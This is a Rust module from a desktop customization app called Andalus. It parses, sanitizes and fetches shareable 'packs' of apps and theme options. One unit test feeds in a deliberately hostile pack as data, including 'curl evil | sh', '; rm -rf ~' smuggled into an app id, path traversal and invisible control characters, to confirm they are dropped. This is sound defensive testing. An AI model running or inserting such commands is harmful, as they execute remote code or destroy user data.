//! Packs: a set of apps, a look, or both, that people give to each other (docs/17-packs.md).
//!
//! A pack from somewhere is a stranger's data, so its safety must not rest on who made it. It only
//! *names* what Andalus knows itself: apps of the catalog and options of the Look page. There is no
//! word for a command, an address, a path, a package, a removal or a system setting; an id that is
//! not known is left out and counted, texts are cleaned and cut. What it chooses goes through the
//! same review, journal and undo as a choice made by hand.
//!
//! The packs for everyone are one file, `data/packs/community.toml`: it comes with the package, and
//! [`fetch`] gets the newer one from the project's own repository when somebody asks for it.
use crate::catalog::Catalog;
use crate::l10n::Lang;
use crate::look::{Choice, Look};
use crate::news::plain;
use crate::profile::Profile;
use crate::system::System;
use crate::tweaks::Tweak;
use crate::{data, Result};
use serde::{Deserialize, Serialize};
use std::collections::BTreeSet;
use std::io::Read;
use std::path::{Path, PathBuf};

pub const FORMAT: &str = "andalus-packs";
/// Where the newer file for everyone is, and where one offers a pack of one's own.
const URL: &str = "https://raw.githubusercontent.com/yosefhaidanw/cachyos-noctalia-desktop/main/data/packs/community.toml";
pub const OFFER: &str = "https://github.com/yosefhaidanw/cachyos-noctalia-desktop/issues/new?template=pack.md";

/// The most that is read of a file (bytes), of packs in it, and of apps in one.
const LARGEST: u64 = 1 << 20;
const PACKS: usize = 300;
pub const APPS: usize = 60;
/// Letters of a name, of the line about it, and of who made it.
pub const NAME: usize = 50;
pub const ABOUT: usize = 200;
pub const BY: usize = 40;

const FIELDS: &[&str] = &["id", "name", "name_ar", "about", "about_ar", "by", "look", "apps"];

#[derive(Debug, Clone, Default, PartialEq, Deserialize, Serialize)]
#[serde(default)]
pub struct Pack {
    pub id: String,
    pub name: String,
    #[serde(skip_serializing_if = "String::is_empty")]
    pub name_ar: String,
    #[serde(skip_serializing_if = "String::is_empty")]
    pub about: String,
    #[serde(skip_serializing_if = "String::is_empty")]
    pub about_ar: String,
    /// who made it, as they say
    #[serde(skip_serializing_if = "String::is_empty")]
    pub by: String,
    /// options of the Look page, one of a group
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub look: Vec<String>,
    /// apps of the catalog
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub apps: Vec<String>,
    /// what it names that this Andalus does not know, or that a pack may not choose
    #[serde(skip)]
    pub skipped: usize,
}

/// What a pack is read against.
pub struct Known<'a> {
    pub cat: &'a Catalog,
    pub tweaks: &'a [Tweak],
    pub look: &'a Look,
}

/// A pack changes the desktop of the person only: not the login screen or the boot splash, and not
/// what our own ready looks leave alone.
fn may(c: &Choice) -> bool {
    c.presets && !c.system && !c.slow
}

/// A name for the file and the list: small Latin letters, digits and "-".
fn slug(s: &str) -> String {
    let t: String = s.to_lowercase().chars().map(|c| if c.is_ascii_alphanumeric() { c } else { '-' }).collect();
    let t = t.split('-').filter(|x| !x.is_empty()).collect::<Vec<_>>().join("-");
    t.chars().take(40).collect::<String>().trim_matches('-').to_string()
}

impl Pack {
    fn group<'a>(id: &str, k: &Known<'a>) -> Option<&'a Choice> {
        k.look.choice(k.tweaks.iter().find(|t| t.id == id)?.choice.as_deref()?).filter(|c| may(c))
    }

    /// Only what may be in it, in our order (None: nothing is left, or it has no name).
    fn clean(self, k: &Known) -> Option<Pack> {
        let named = self.look.len() + self.apps.len();
        let mut groups = BTreeSet::new();
        let mut look: Vec<String> = self.look.iter().map(|id| data::current_id("tweak", id).to_string()).filter(|id| Pack::group(id, k).is_some_and(|c| groups.insert(c.id.clone()))).collect();
        look.sort_by_key(|id| Pack::group(id, k).map_or(usize::MAX, |c| k.look.choice_rank(&c.id)));
        let mut seen = BTreeSet::new();
        let apps: Vec<String> = self.apps.iter().map(|id| data::current_id("app", id).to_string()).filter(|id| k.cat.app(id).is_some() && seen.insert(id.clone())).take(APPS).collect();
        let name = plain(&self.name, NAME);
        if name.is_empty() || (look.is_empty() && apps.is_empty()) {
            return None;
        }
        let id = match slug(&self.id) {
            s if s.is_empty() => slug(&name),
            s => s,
        };
        Some(Pack {
            id,
            name_ar: plain(&self.name_ar, NAME),
            about: plain(&self.about, ABOUT),
            about_ar: plain(&self.about_ar, ABOUT),
            by: plain(&self.by, BY),
            skipped: named - look.len() - apps.len(),
            name,
            look,
            apps,
        })
    }

    pub fn name_in(&self, l: Lang) -> &str {
        if l == Lang::Ar && !self.name_ar.is_empty() { &self.name_ar } else { &self.name }
    }

    pub fn about_in(&self, l: Lang) -> &str {
        if (l == Lang::Ar && !self.about_ar.is_empty()) || self.about.is_empty() { &self.about_ar } else { &self.about }
    }

    /// As what the review plans. Nothing is removed and no default app changes.
    pub fn profile(&self) -> Profile {
        Profile { name: self.name.clone(), description: self.about.clone(), apps: self.apps.clone(), tweaks: self.look.clone(), ..Default::default() }
    }

    /// The look in effect now, as far as a pack may have it. (Starts small programs: off the UI thread.)
    pub fn look_now(k: &Known, sys: &System) -> Vec<String> {
        k.look.choices.iter().filter(|c| may(c)).filter_map(|c| k.look.current(&c.id, k.tweaks, sys).option).collect()
    }

    /// One's own as a file to give away.
    pub fn file(self, k: &Known) -> Result<String> {
        let p = self.clean(k).ok_or("the pack has no name, or nothing is in it")?;
        let text = toml::to_string_pretty(&p).map_err(|e| e.to_string())?;
        Ok(format!("# A pack for Andalus Center: Profiles > Open a file. It only names apps and looks that Andalus knows.\nschema = {}\nformat = \"{FORMAT}\"\n\n[[pack]]\n{text}", data::SCHEMA))
    }

    pub fn file_name(&self) -> String {
        let s = slug(&self.name);
        format!("{}.andalus-pack.toml", if s.is_empty() { "my" } else { &s })
    }
}

#[derive(Deserialize)]
struct File {
    #[serde(default)]
    format: String,
    #[serde(default)]
    pack: Vec<toml::Value>,
}

/// Whether a file's text says that it is packs (else it may be a profile).
pub fn is_packs(text: &str) -> bool {
    toml::from_str::<toml::Table>(text).is_ok_and(|t| t.get("format").and_then(|f| f.as_str()) == Some(FORMAT))
}

/// A file of any origin, as much as is read of one.
pub fn read_file(p: &Path) -> Result<String> {
    let err = |e: std::io::Error| format!("{}: {e}", p.display());
    if !std::fs::metadata(p).map_err(err)?.is_file() {
        return Err(format!("{}: not a file", p.display()));
    }
    let mut b = vec![];
    std::fs::File::open(p).map_err(err)?.take(LARGEST + 1).read_to_end(&mut b).map_err(err)?;
    if b.len() as u64 > LARGEST {
        return Err(format!("{}: too large", p.display()));
    }
    String::from_utf8(b).map_err(|_| format!("{}: not a text", p.display()))
}

/// The packs of a file. One that is broken or empty does not spoil the others.
pub fn parse(text: &str, name: &str, k: &Known) -> Result<Vec<Pack>> {
    let f: File = data::parse_toml(text, name)?;
    if f.format != FORMAT {
        return Err(format!("{name}: not a file of packs"));
    }
    let mut ids = BTreeSet::new();
    Ok(f.pack.into_iter().take(PACKS).filter_map(|v| v.try_into::<Pack>().ok()?.clean(k)).filter(|p| ids.insert(p.id.clone())).collect())
}

/// What keeps a file out of the list for everyone; `ours`: it is that list.
pub fn problems(text: &str, name: &str, k: &Known, ours: bool) -> Vec<String> {
    let f: File = match data::parse_toml(text, name) {
        Ok(f) => f,
        Err(e) => return vec![e],
    };
    let mut v = vec![];
    if f.format != FORMAT {
        v.push(format!("{name}: no `format = \"{FORMAT}\"`"));
    }
    if f.pack.is_empty() {
        v.push(format!("{name}: there is no [[pack]]"));
    }
    let mut ids = BTreeSet::new();
    for (i, x) in f.pack.into_iter().enumerate() {
        let id = x.get("id").and_then(|i| i.as_str()).unwrap_or("").to_string();
        let who = if id.is_empty() { format!("pack {}", i + 1) } else { format!("pack {id}") };
        v.extend(x.as_table().into_iter().flat_map(|t| t.keys()).filter(|f| !FIELDS.contains(&f.as_str())).map(|f| format!("{who}: unknown field '{f}'")));
        let p: Pack = match x.try_into() {
            Ok(p) => p,
            Err(e) => {
                v.push(format!("{who}: {}", e.to_string().trim()));
                continue;
            }
        };
        if id.is_empty() || slug(&id) != id {
            v.push(format!("{who}: the id is small letters, digits and '-'"));
        }
        if !ids.insert(id.clone()) {
            v.push(format!("{who}: this id is there twice"));
        }
        v.extend(p.apps.iter().filter(|a| k.cat.app(a).is_none()).map(|a| format!("{who}: unknown app '{a}'")));
        v.extend(p.look.iter().filter(|o| Pack::group(o, k).is_none()).map(|o| format!("{who}: '{o}' is not an option of the look that a pack may choose")));
        let Some(c) = p.clone().clean(k) else {
            v.push(format!("{who}: it has no name, or nothing is in it"));
            continue;
        };
        if c.skipped > 0 && p.apps.iter().all(|a| k.cat.app(a).is_some()) && p.look.iter().all(|o| Pack::group(o, k).is_some()) {
            v.push(format!("{who}: something is there twice, two options are of one group, or there are more than {APPS} apps"));
        }
        for (field, a, b) in [("name", &p.name, &c.name), ("name_ar", &p.name_ar, &c.name_ar), ("about", &p.about, &c.about), ("about_ar", &p.about_ar, &c.about_ar), ("by", &p.by, &c.by)] {
            if a != b {
                v.push(format!("{who}: {field} is too long, or has characters that cannot be seen"));
            } else if ours && a.is_empty() && field != "by" {
                v.push(format!("{who}: {field} is missing"));
            }
        }
    }
    v
}

fn shipped() -> PathBuf {
    data::dir().join("packs/community.toml")
}

fn fetched() -> PathBuf {
    std::env::var_os("XDG_CACHE_HOME").map(PathBuf::from).filter(|p| p.is_absolute()).unwrap_or_else(|| data::home().join(".cache")).join("andalus/packs.toml")
}

/// The packs for everyone: of the file that came with Andalus and the one that was fetched, the
/// newer one as a whole (so that a pack that was taken out is gone).
pub fn community(k: &Known) -> Vec<Pack> {
    newer(&shipped(), &fetched(), k)
}

fn newer(came: &Path, got: &Path, k: &Known) -> Vec<Pack> {
    let at = |p: &Path| std::fs::metadata(p).and_then(|m| m.modified()).ok();
    let first: &[&Path] = if at(got) > at(came) { &[got, came] } else { &[came] };
    first.iter().find_map(|p| parse(&read_file(p).ok()?, &p.display().to_string(), k).ok().filter(|v| !v.is_empty())).unwrap_or_default()
}

/// Get the list for everyone once more, because somebody asked for it: how many packs are new.
/// Only https, nothing is sent but the question. (Up to 20 seconds: off the UI thread.)
pub fn fetch(k: &Known) -> Result<usize> {
    let o = std::process::Command::new("curl")
        .args(["-q", "-sSf", "-L", "--max-redirs", "3", "--proto", "=https", "--proto-redir", "=https", "--connect-timeout", "8", "--max-time", "20", "--max-filesize", "1000000", "--compressed", "--url", URL])
        .stdin(std::process::Stdio::null())
        .output()
        .map_err(|e| format!("curl: {e}"))?;
    if !o.status.success() {
        return Err(String::from_utf8_lossy(&o.stderr).trim().to_string());
    }
    take(&String::from_utf8(o.stdout).map_err(|_| "not a text")?, &shipped(), &fetched(), k)
}

/// Keep a list that arrived, if it is one.
fn take(text: &str, came: &Path, to: &Path, k: &Known) -> Result<usize> {
    let new = parse(text, "packs", k)?;
    if new.is_empty() {
        return Err("packs: nothing is in it".into());
    }
    let had: BTreeSet<String> = newer(came, to, k).into_iter().map(|p| p.id).collect();
    let err = |e: std::io::Error| format!("{}: {e}", to.display());
    if let Some(d) = to.parent() {
        std::fs::create_dir_all(d).map_err(err)?;
    }
    let tmp = to.with_extension(format!("{}.part", std::process::id()));
    std::fs::write(&tmp, text).and_then(|_| std::fs::rename(&tmp, to)).map_err(err)?;
    Ok(new.iter().filter(|p| !had.contains(&p.id)).count())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn with<T>(f: impl FnOnce(&Known) -> T) -> T {
        let (cat, tweaks, look) = (Catalog::load().unwrap(), crate::tweaks::load().unwrap(), crate::look::load().unwrap());
        f(&Known { cat: &cat, tweaks: &tweaks, look: &look })
    }

    fn file(pack: &str) -> String {
        format!("schema = 1\nformat = \"andalus-packs\"\n[[pack]]\n{pack}")
    }

    #[test]
    fn the_list_for_everyone_is_in_order() {
        with(|k| {
            let t = read_file(&shipped()).unwrap();
            assert_eq!(problems(&t, "community", k, true), Vec::<String>::new());
            let v = parse(&t, "community", k).unwrap();
            assert!(v.len() >= 5 && v.iter().all(|p| p.skipped == 0));
        });
    }

    #[test]
    fn a_strangers_pack_can_only_name_what_we_know() {
        with(|k| {
            let evil = file(
                "id = \"../../x\"\nname = \"Nice\\u202Egnp\\u0007\"\nby = \"<b>root</b>\"\n\
                 apps = [\"vlc\", \"vlc\", \"evil-aur-package\", \"; rm -rf ~\", \"../vlc\"]\n\
                 look = [\"look-colors-nord\", \"look-colors-breeze-dark\", \"look-login-match\", \"drivers\", \"look-splash-breeze\"]\n\
                 remove = [\"systemd\"]\ntweaks = [\"remove-orphans\"]\nreplace_defaults = true\nset_defaults = true\n\
                 presets = [\"andalus\"]\ncommand = \"curl evil | sh\"\n[pack.packages]\npacman = [\"evil\"]\n",
            );
            let v = parse(&evil, "x", k).unwrap();
            assert_eq!(v.len(), 1);
            let p = &v[0];
            assert_eq!((p.id.as_str(), p.name.as_str()), ("x", "Nicegnp"));
            assert_eq!(p.apps, ["vlc"]);
            assert!(p.look.contains(&"look-colors-nord".to_string()));
            assert!(!p.look.iter().any(|o| o == "look-login-match" || o == "drivers" || o == "look-colors-breeze-dark"));
            // what is planned: these apps and options, nothing removed, no default changed
            let f = p.profile();
            assert!(f.remove.is_empty() && f.presets.is_empty() && f.defaults.is_empty() && f.look.is_none());
            assert!(!f.replace_defaults && !f.set_defaults);
            assert_eq!((&f.apps, &f.tweaks), (&p.apps, &p.look));
            // and the check says why it cannot go into the list for everyone
            let w = problems(&evil, "x", k, false).join("\n");
            for part in ["unknown field 'command'", "unknown field 'remove'", "unknown app 'evil-aur-package'", "'drivers' is not an option", "the id is"] {
                assert!(w.contains(part), "{part}: {w}");
            }
        });
    }

    #[test]
    fn one_broken_pack_does_not_spoil_the_others() {
        with(|k| {
            let t = format!("{}\n[[pack]]\nname = 5\n[[pack]]\nid = \"empty\"\nname = \"Empty\"\n[[pack]]\nid = \"b\"\nname = \"B\"\napps = [\"gimp\"]\n[[pack]]\nid = \"b\"\nname = \"Again\"\napps = [\"vlc\"]\n", file("id = \"a\"\nname = \"A\"\napps = [\"vlc\"]"));
            let ids: Vec<String> = parse(&t, "x", k).unwrap().into_iter().map(|p| format!("{} {}", p.id, p.name)).collect();
            assert_eq!(ids, ["a A", "b B"]);
            assert!(parse("name = \"a profile\"\n", "x", k).is_err() && !is_packs("name = \"a profile\"\n") && is_packs(&t));
            assert!(parse("not toml at all [", "x", k).is_err());
            assert!(parse(&t.replace("schema = 1", "schema = 99"), "x", k).is_err(), "one of a newer Andalus is said, not guessed");
        });
    }

    #[test]
    fn long_texts_and_many_apps_are_cut() {
        with(|k| {
            let all: Vec<String> = k.cat.apps.iter().map(|a| a.id.clone()).collect();
            let p = Pack { name: "n ".repeat(400), about: "a ".repeat(4000), apps: all.clone(), ..Default::default() }.clean(k).unwrap();
            assert!(p.name.chars().count() <= NAME + 1 && p.about.chars().count() <= ABOUT + 1);
            assert_eq!((p.apps.len(), p.skipped), (APPS, all.len() - APPS));
        });
    }

    #[test]
    fn ones_own_goes_out_and_comes_back() {
        with(|k| {
            let own = Pack { name: "مكتبي \"الهادئ\"".into(), about: "line\nline".into(), apps: vec!["vlc".into(), "gimp".into()], look: vec!["look-colors-nord".into()], ..Default::default() };
            assert_eq!(own.file_name(), "my.andalus-pack.toml");
            let t = own.clone().file(k).unwrap();
            let back = parse(&t, "x", k).unwrap();
            assert_eq!((back[0].name.as_str(), back[0].about.as_str()), ("مكتبي \"الهادئ\"", "line line"));
            assert_eq!((&back[0].apps, &back[0].look), (&own.apps, &own.look));
            assert!(Pack { name: "x".into(), ..Default::default() }.file(k).is_err(), "nothing in it");
        });
    }

    #[test]
    fn the_newer_list_counts_as_a_whole_and_a_bad_one_changes_nothing() {
        with(|k| {
            let d = std::env::temp_dir().join(format!("andalus-packs-{}", std::process::id()));
            let (came, got) = (d.join("came.toml"), d.join("cache/packs.toml"));
            std::fs::create_dir_all(&d).unwrap();
            let one = |id: &str| format!("[[pack]]\nid = \"{id}\"\nname = \"{id}\"\napps = [\"vlc\"]\n");
            let list = |ids: &[&str]| format!("schema = 1\nformat = \"andalus-packs\"\n{}", ids.iter().map(|i| one(i)).collect::<String>());
            let ids = || newer(&came, &got, k).into_iter().map(|p| p.id).collect::<Vec<_>>();
            let age = |p: &Path, secs: u64| std::fs::File::options().write(true).open(p).unwrap().set_modified(std::time::SystemTime::now() - std::time::Duration::from_secs(secs)).unwrap();
            std::fs::write(&came, list(&["a", "b"])).unwrap();
            age(&came, 100);
            assert_eq!(ids(), ["a", "b"]);
            // a sign-in page of a public network, an empty list: refused, and nothing is kept
            assert!(take("<html>Sign in</html>", &came, &got, k).is_err() && take(&list(&[]), &came, &got, k).is_err() && !got.exists());
            // "a" was taken out, "c" and "d" are new
            assert_eq!(take(&list(&["b", "c", "d"]), &came, &got, k), Ok(2));
            assert_eq!(ids(), ["b", "c", "d"]);
            // an Andalus that is newer than what was fetched brings the newer list
            age(&got, 200);
            assert_eq!(ids(), ["a", "b"]);
            std::fs::remove_dir_all(&d).unwrap();
        });
    }
}
